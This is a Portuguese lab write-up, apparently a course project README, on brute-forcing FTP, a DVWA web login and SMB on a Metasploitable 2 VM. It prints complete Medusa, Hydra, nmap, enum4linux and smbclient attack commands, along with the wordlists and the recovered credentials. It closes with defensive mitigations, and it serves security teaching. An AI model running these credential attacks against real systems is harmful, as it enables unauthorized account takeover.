# DESAFIO: Ataque de Brute Force de Senhas com Medusa e Kali Linux

## 📋 Sobre o Projeto

Projeto prático desenvolvido como parte do desafio da [DIO](https://dio.me), utilizando **Kali Linux** e a ferramenta **Medusa** para simular cenários de ataque de força bruta em um ambiente controlado com **Metasploitable 2**.

> ⚠️ **Aviso Legal:** Este projeto foi realizado exclusivamente em ambiente de laboratório controlado, com fins educacionais. Nunca utilize estas técnicas em sistemas sem autorização expressa.

---

## 📂 Estrutura do Repositório

```
desafio-brute-force-medusa-kali-linux/
├── README.md              ← Documentação completa do projeto
├── images/                ← Evidências dos testes realizados
├── wordlists/             ← Listas de usuários e senhas utilizadas
│   ├── users.txt          ← Usuários para FTP/Web
│   ├── senhas.txt         ← Senhas para FTP
│   ├── pass.txt           ← Senhas refinadas para Web (DVWA)
│   ├── smb_user.txt       ← Usuários enumerados via SMB
│   └── senhas_spray.txt   ← Dicionário para Password Spraying
└── scripts/               ← Automação dos comandos executados
    ├── ataque-ftp.sh      ← Força bruta em FTP (Medusa)
    ├── ataque-dvwa.sh     ← Força bruta em formulário Web (Hydra)
    └── ataque-smb.sh      ← Enumeração e Password Spraying em SMB
```

---

## 🖥️ Ambiente Utilizado

| Máquina | Sistema | Função |
|---------|---------|--------|
| Kali Linux | Kali Linux (última versão) | Atacante |
| Metasploitable 2 | Ubuntu (vulnerável) | Alvo |

**Virtualização:** Oracle VirtualBox  
**Rede:** Host-Only (rede isolada entre as VMs)

---

## 🔍 Reconhecimento (Nmap)

Antes de iniciar os testes de força bruta e exploração, realizou-se uma varredura de portas e enumeração de versões contra o alvo vulnerável (`192.168.56.101`) para identificar quais serviços estavam ativos e expostos.

**Comando utilizado:**
```bash
nmap -sV -sC -Pn 192.168.56.101 -oN varredura.txt
```

- `-sV`: Identificação de versões dos serviços rodando em cada porta
- `-sC`: Execução de scripts padrão (*Nmap Scripting Engine - NSE*) para detecção de vulnerabilidades comuns
- `-Pn`: Trata o host como online (ignora detecção prévia por ping ICMP)
- `-oN varredura.txt`: Salva o resultado em formato legível em arquivo de texto

**Principais serviços e portas identificadas para os cenários do projeto:**
- **Porta 21/TCP:** `vsftpd 2.3.4` (Serviço FTP - direcionado no **Cenário 1**)
- **Porta 80/TCP:** `Apache httpd 2.2.8` (Servidor Web hospedando o DVWA - direcionado no **Cenário 2**)
- **Portas 139 e 445/TCP:** `Samba smbd 3.0.20-Debian` (Compartilhamento SMB - direcionado no **Cenário 3**)

![Varredura e reconhecimento com Nmap](images/00-reconhecimento-nmap.jpg)

---

## 📁 Wordlists Utilizadas

Para simular os ataques de força bruta de forma controlada, foram criadas duas listas simples no Kali Linux:

- [`wordlists/users.txt`](wordlists/users.txt): lista de usuários iniciais (`user`, `msfadmin`, `admin`, `root`).
- [`wordlists/senhas.txt`](wordlists/senhas.txt): lista ampla de senhas para o teste inicial em FTP.
- [`wordlists/pass.txt`](wordlists/pass.txt): dicionário reduzido de senhas comuns utilizado no ataque web ao DVWA.
- [`wordlists/smb_user.txt`](wordlists/smb_user.txt): lista de usuários extraídos diretamente da máquina alvo via enumeração SMB com `enum4linux`.
- [`wordlists/senhas_spray.txt`](wordlists/senhas_spray.txt): dicionário com senhas corporativas fracas e padrões comuns para o ataque de *Password Spraying*.

**Comandos utilizados para criação:**
```bash
# Wordlists iniciais
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "senha123\narquivo456\nTESTE123\nLOGIN123\n123456\npassword\nqwerty\nmsfadmin\n456123\n987654\n102030" > senhas.txt

# Wordlists baseadas em enumeração SMB
echo -e "user\nmsfadmin\nservice\nroot\ntomcat55\npostgres\nftp\npostfix" > smb_user.txt
echo -e "password\n123456\nWelcome123\nmsfadmin\nuser\nservice\npostgres\ntomcat" > senhas_spray.txt
```

> 💡 **Nota técnica:** O parâmetro `-e` no `echo` habilita a interpretação de sequências de escape, sendo necessário usar `\n` para que cada item fique em uma linha separada.

![Criação das wordlists no Kali Linux](images/01-criacao-wordlists.jpg)
![Criação das wordlists específicas para o ataque SMB](images/08-criacao-wordlists-smb.jpg)

---

## 🔓 Cenário 1: Força Bruta em FTP

Neste cenário, foi realizado um ataque de força bruta contra o serviço **FTP** rodando na máquina vulnerável (porta 21). Utilizou-se o **Medusa** com as wordlists criadas para testar combinações de usuários e senhas em paralelo.

**Comando utilizado:**
```bash
medusa -h 192.168.56.101 -U users.txt -P senhas.txt -M ftp -t 6
```

- `-h 192.168.56.101`: Endereço IP do alvo (Metasploitable 2)
- `-U users.txt`: Lista de nomes de usuários para testar
- `-P senhas.txt`: Dicionário de senhas
- `-M ftp`: Módulo de serviço direcionado (FTP)
- `-t 6`: Quantidade de tarefas/threads simultâneas

**Resultado:**
O Medusa identificou com sucesso uma credencial válida no serviço FTP:
> `ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]`

![Sucesso no ataque de força bruta contra FTP com Medusa](images/02-ataque-ftp-sucesso.jpg)

---

## 🌐 Cenário 2: Ataque em Formulário Web (DVWA)

Neste cenário, o objetivo foi automatizar tentativas de autenticação em um formulário web contra a aplicação vulnerável **DVWA (Damn Vulnerable Web Application)** hospedada no Metasploitable 2.

### 🔬 Investigação Técnica: Limitações do Medusa e Falsos Positivos (HTTP 302)

Ao executar os primeiros testes com o módulo `http` e `web-form` do Medusa, a ferramenta marcou praticamente **todas as tentativas como `[SUCCESS]`**, gerando uma grande quantidade de falsos positivos.

Para compreender a causa raiz, realizou-se uma inspeção manual do tráfego com o utilitário `curl`:
```bash
curl -i -s -X POST -d "username=admin&password=123&Login=Login" http://192.168.56.101/dvwa/login.php | head -n 20
```

**Diagnóstico identificado:**
1. O endpoint `/dvwa/login.php` respondeu com `HTTP/1.1 302 Found` e corpo vazio (`Content-Length: 0`), acompanhado do cookie `security=high`.
2. Como o módulo HTTP do Medusa v2.3 avalia apenas o corpo imediato da resposta e não segue redirecionamentos 302 nesse módulo, a ausência da string de erro no corpo imediato fazia a ferramenta assumir incorretamente que o login havia sido bem-sucedido.

![Investigação com cURL revelando redirecionamento 302](images/03-investigacao-curl-dvwa.jpg)
![Falsos positivos obtidos com o Medusa](images/04-medusa-falsos-positivos-dvwa.jpg)

---

### 🚀 Resolução e Sucesso com THC-Hydra (`http-post-form`)

Demonstrando adaptabilidade técnica e alinhado com a proposta flexível do desafio, o teste desse endpoint foi migrado para o **THC-Hydra** com ajuste da segurança do DVWA para `low`. O Hydra possui suporte nativo robusto a formulários web e acompanhamento de respostas HTTP.

**Comando utilizado:**
```bash
hydra -V -L users.txt -P pass.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

- `-V`: Modo detalhado (verbose), exibindo cada tentativa em tempo real
- `-L users.txt` e `-P pass.txt`: Dicionários de usuários e senhas
- `http-post-form`: Módulo de ataque a formulários HTTP via método POST
- `"ENDPOINT:BODY:FAIL_STRING"`: Sintaxe precisa contendo a URL, parâmetros do form e a condição de falha (`Login failed`)

**Resultado:**
O Hydra descartou com precisão todas as tentativas inválidas e capturou exclusivamente a credencial correta do DVWA:
> `[80][http-post-form] host: 192.168.56.101   login: admin   password: password`  
> `1 of 1 target successfully completed, 1 valid password found`

![Sucesso preciso no ataque web DVWA com Hydra](images/05-sucesso-hydra-dvwa.jpg)

---

## 🔑 Cenário 3: Password Spraying em SMB com Enumeração de Usuários

Neste cenário, foi simulada uma cadeia de ataque completa contra o serviço **SMB (Server Message Block - porta 445)**:
1. **Enumeração de contas reais** via `enum4linux`
2. **Filtragem e criação de wordlist direcionada**
3. **Password Spraying** com o **Medusa** (módulo `smbnt`)
4. **Validação de acesso e listagem de recursos** utilizando o `smbclient`

---

### 1. Enumeração e Extração de Usuários
Utilizou-se a ferramenta `enum4linux` para consultar informações RPC/SMB sem credenciais prévias e extrair contas válidas existentes no sistema:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
grep "Local User" enum4_output.txt
```

Com o resultado, identificou-se usuários como `msfadmin`, `user`, `service`, `root`, `postgres` e `tomcat55`.

![Enumeração do serviço SMB com enum4linux](images/06-enumeracao-enum4linux.jpg)
![Extração e filtragem de usuários locais com grep](images/07-extracao-usuarios-smb.jpg)

---

### 2. Execução do Password Spraying com Medusa
Diferente da força bruta clássica (que testa centenas de senhas em um só usuário correndo risco de bloqueio de conta), o **Password Spraying** testa senhas comuns contra múltiplos usuários de forma cadenciada.

**Comando utilizado:**
```bash
medusa -h 192.168.56.101 -U smb_user.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

- `-M smbnt`: Módulo direcionado para autenticação SMB/NTLM
- `-t 2`: Limite de threads para evitar saturação do serviço
- `-T 50`: Timeout de conexão

**Resultado obtido:**
O Medusa identificou acessos válidos com permissões administrativas em compartilhamentos de rede:
> `ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: user Password: user [SUCCESS (ADMIN$ - Access Allowed)]`  
> `ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]`

![Sucesso no Password Spraying SMB com Medusa](images/09-medusa-password-spraying-smb.jpg)

---

### 3. Validação do Acesso com `smbclient`

Para atestar o impacto e confirmar a validade das credenciais descobertas, utilizou-se o `smbclient`:

#### A) Teste negativo (forçando falha de autenticação com senha incorreta):
```bash
smbclient -L //192.168.56.101 -U msfadmin
# Digitada senha incorreta propositalmente
```
> Resultado: `session setup failed: NT_STATUS_LOGON_FAILURE`

![Falha de autenticação forçada no SMB](images/10-smbclient-falha-auth.jpg)

#### B) Teste positivo (autenticação com a credencial descoberta):
```bash
smbclient -L //192.168.56.101 -U msfadmin
# Digitada a senha descoberta: msfadmin
```
> Resultado: Acesso autorizado e listagem completa dos compartilhamentos (`print$`, `tmp`, `opt`, `IPC$`, `ADMIN$`, `msfadmin`).

![Sucesso na listagem de compartilhamentos SMB com credencial válida](images/11-smbclient-sucesso-listagem.jpg)

---

## 🛡️ Medidas de Mitigação e Prevenção

Para proteger ambientes corporativos contra os vetores explorados neste laboratório (enumeração SMB, força bruta em formulários web e *password spraying*), recomenda-se a aplicação das seguintes camadas de defesa:

* **Autenticação Multifator (MFA):** Mesmo que um atacante comprometa o usuário e a senha por meio de vazamentos ou força bruta, o acesso imediato é bloqueado pela ausência do segundo fator — gerando um alerta crítico que permite à equipe de defesa identificar o incidente e agir a tempo.
* **Política de Senhas Fortes e Únicas:** Eliminar credenciais padrão (`admin:password`, `msfadmin:msfadmin`) e exigir senhas complexas e longas inviabiliza ataques baseados em *wordlists* comuns e evita o movimento lateral por reutilização de senhas entre serviços (SMB, SSH, Web).
* **Bloqueio de IP e Rate Limiting (*Account Lockout*):** Configurar ferramentas como **Fail2Ban** ou regras de WAF/firewall para limitar tentativas consecutivas de login e bloquear temporariamente endereços IP que apresentem comportamento automatizado.
* **Desativação de Enumeração Anônima (*Null Session*):** Restringir o acesso não autenticado ao serviço SMB/Samba (ex.: configurando `restrict anonymous = 2` no `smb.conf`), impedindo que ferramentas como o `enum4linux` extraiam a lista de usuários válidos da rede.
* **Monitoramento Inteligente de Logs e Comportamento (SIEM / IA):** Centralizar logs de autenticação e aplicar análise comportamental (incluindo modelos baseados em IA) para detectar anomalias sutis, como tentativas distribuídas de *Password Spraying* (poucas tentativas espaçadas em múltiplas contas).
* **Segmentação de Rede:** Isolar serviços administrativos e protocolos internos (como SMB, FTP e SSH) em VLANs restritas ou atrás de VPN, garantindo que nunca fiquem expostos diretamente à internet ou a redes não confiáveis.
* **Auditorias Contínuas (Red Team / Pentest):** Realizar testes periódicos de intrusão utilizando ferramentas como **Medusa**, **Hydra** e **Nmap** para validar a eficácia dos controles aplicados antes que sejam explorados por agentes maliciosos.

---

## 💡 Principais Aprendizados

* **O básico negligenciado é a maior porta de entrada:** Ataques bem-sucedidos nem sempre dependem de vulnerabilidades técnicas complexas ou *exploits* sofisticados; serviços expostos sem necessidade, ausência de controles mínimos de acesso e senhas fracas são suficientes para comprometer um servidor inteiro.
* **Automação versus Inteligência:** Ferramentas como Medusa e Hydra aceleram drasticamente a auditoria, mas exigem análise crítica do auditor (inspeção de cabeçalhos HTTP, eliminação de falsos positivos e cruzamento de dados da fase de enumeração).
* **Postura Preventiva:** A segurança da informação tende a falhar quando os fundamentos básicos são ignorados — aplicar o princípio do menor privilégio e endurecer (*hardening*) configurações padrão reduz drasticamente a superfície de ataque.

---

## 🔗 Referências

- [DIO](https://dio.me)
- [Medusa - Documentação](https://github.com/jmk-foofus/medusa)
- [Metasploitable 2](https://sourceforge.net/projects/metasploitable/)
- [DVWA](https://github.com/digininja/DVWA)
